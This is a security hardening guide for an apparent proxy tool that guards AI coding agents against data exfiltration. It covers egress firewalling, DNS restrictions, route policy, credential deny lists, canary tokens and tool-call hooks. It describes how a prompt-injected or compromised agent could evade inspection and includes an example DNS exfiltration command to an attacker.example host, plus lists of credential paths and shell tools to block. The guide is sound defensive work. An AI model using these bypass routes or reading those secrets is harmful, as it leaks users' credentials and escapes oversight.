# Hardening against deliberate exfiltration

[Documentation index](../README.md) · [Threat model](threat-model.md) · [Detection and protection scope](detection.md)

Content inspection reduces accidental disclosure when an agent sends plain or commonly encoded secrets through a mapped HTTPS endpoint. Pattern matching cannot stop a prompt-injected or compromised agent that controls the encoding, splits values across requests, encrypts payloads, or bypasses the proxy directly from a shell.

This guide covers the host, network, permission, and detection controls that close those gaps.

## 1. Egress control

Network egress control—not content inspection—is the primary control against deliberate exfiltration. An agent with shell or tool access can open direct sockets to arbitrary hosts unless the host OS or network boundary forces all outbound traffic through the local proxy.

### Container or network namespace isolation

The strongest local setup runs the coding agent inside a container or Linux network namespace whose only network path is the loopback proxy listener:

- Remove default external routes from the agent namespace and expose only the local `agent-dlp` proxy port (`127.0.0.1:8080` by default) over a dedicated loopback bridge or Unix-to-TCP forwarder.
- Run the proxy and Headroom outside the agent namespace so the agent cannot read the CA private key, `dlp-policy.toml`, or proxy process memory.
- Restrict DNS inside the namespace so the agent cannot resolve arbitrary external hostnames.

### Linux `nftables` owner matching

When running directly on a Linux host, run the coding agent under a dedicated unprivileged account (for example `agent-runner`) separate from the account running `agent-dlp`, and block direct outbound traffic for that UID except loopback traffic to the proxy:

```nft
table inet agent_egress {
  chain output {
    type filter hook output priority 0; policy accept;
    meta skuid "agent-runner" oifname "lo" tcp dport 8080 accept
    meta skuid "agent-runner" oifname != "lo" drop
  }
}
```

Do not leave UDP/TCP port 53 or a local stub resolver unrestricted for `agent-runner` (see [DNS exfiltration](#dns-exfiltration-via-local-stub-resolvers) below).

### Windows isolation and firewall boundaries

**Per-program Windows Defender Firewall rules on `claude.exe`, `codex.exe`, or `opencode.exe` do not prevent deliberate exfiltration.** Tool-using coding agents spawn child processes (`powershell.exe`, `cmd.exe`, `curl.exe`, `python.exe`, `node.exe`, `git.exe`, and language toolchains) that do not inherit per-program outbound firewall blocks.

For effective egress containment on Windows, isolate the entire agent process tree using one of:

- **Windows Sandbox or a Hyper-V VM** with networking disabled or routed strictly through a host proxy gateway.
- **WSL2 network namespace isolation** where the agent runs inside a restricted namespace with no direct external route.
- **A dedicated local Windows user or AppContainer SID** paired with outbound firewall rules scoped to the user SID (`LocalUser` / `LocalUserOwner`) rather than individual executable paths, while also restricting local DNS resolution.

### DNS exfiltration via local stub resolvers

Both Linux `nftables` `meta skuid` rules and Windows user-SID firewall rules can be bypassed via DNS exfiltration (for example `nslookup <hex-payload>.attacker.example`) whenever queries are forwarded through a local system stub resolver (`systemd-resolved` on Linux or `dnscache` on Windows). Because the stub resolver sends the upstream UDP/TCP DNS packet under a system service account, UID/SID output filters do not block the outbound lookup.

Pair owner-based firewalling with one of the following:

- Network-namespace, container, or VM isolation with no external DNS forwarder (the proxy performs upstream DNS resolution on behalf of allowed HTTPS routes).
- An internal DNS resolver that resolves only approved internal domains and blocks recursive external queries from the agent environment.

## 2. Strict route policy

Enable strict route policy with `agent-dlp --route-policy strict start` or `DLP_ROUTE_POLICY=strict` (see [Route coverage policy](../reference/configuration.md#route-coverage-policy)).

- **What it closes:** Unregistered paths on configured API hosts return local HTTP 403 before forwarding, and detections inside JSON keys, numbers, or preserved protocol metadata fields return local HTTP 422.
- **What it does not close:** Traffic sent to hosts not listed in the built-in routes or operator route packs, non-proxied shell commands, WebSocket connections outside mapped endpoints, and data sent through an allowed route using custom obfuscation or encryption.

## 3. Least access and credential hygiene

Limit what sensitive material is reachable inside the agent's working environment:

- Run each coding agent in its own workspace sandbox mode with read/write access restricted to the project directory.
- Deny reads of `.env`, private keys (`*.key`, `*.p12`, `*.pfx`), `~/.ssh`, `~/.gnupg`, `~/.aws/credentials`, `~/.mitmproxy`, and `dlp-policy.toml` in the agent's permission configuration and via [agent-native runtime hooks](../reference/cli.md#agent-native-runtime-hooks).
- Keep long-lived production credentials out of the local workspace. Prefer short-lived, narrowly scoped tokens issued on demand by a secret manager.
- Use dedicated test accounts and synthetic fixtures during local development and agent runs.

## 4. Canary tokens for detection of use

Plant decoy credentials (canary tokens such as decoy cloud IAM keys, API tokens, or webhook URLs that alert on access) in locations an agent or prompt-injected tool might read. Encoding, splitting, or encrypting a stolen value may evade egress inspection, but an attacker who actually uses a stolen credential triggers the canary alert.

## 5. Tool-call monitoring with runtime hooks

Enable [agent-native runtime hooks](../reference/cli.md#agent-native-runtime-hooks) (`agent-dlp hooks install --runtime <runtime> --mode enforce`) to inspect prompts, tool inputs, restricted credential paths, and supported tool outputs before they leave the tool boundary:

- Built-in `PreToolUse` path rules block direct reads of `.env`, private keys, `~/.ssh`, `~/.gnupg`, `~/.aws/credentials`, `~/.mitmproxy`, and `dlp-policy.toml`.
- Enable `scan_encoded_values = true` (or `DLP_SCAN_ENCODED_VALUES=1`) in local policy when you want `agent-dlp scan`, `agent-dlp sanitize`, runtime hooks, and the proxy to inspect bounded base64/base64url/hex blobs and encoded `block_terms`/`deny_terms`.
- Configure `[block_terms]` in `dlp-policy.toml` to hard-block requests containing strictly restricted terms (HTTP `403` / `policy_blocked`) rather than forwarding redacted surrounding context.
- Set `media_images = "block"` (or `DLP_MEDIA_IMAGES=block`) in `dlp-policy.toml` to reject uninspected screenshots and inline/referenced image blocks across Anthropic, OpenAI, Gemini, and `data:image/` URIs (HTTP `403` / `media_blocked`). Non-image binary formats (such as PDFs or audio) remain outside this toggle.
- Review or block shell tool invocations that pipe sensitive files through encoding or archival utilities (`base64`, `xxd`, `od`, `gzip`, `tar`, `curl`, or `nslookup`) using agent command allowlists and permission prompts.
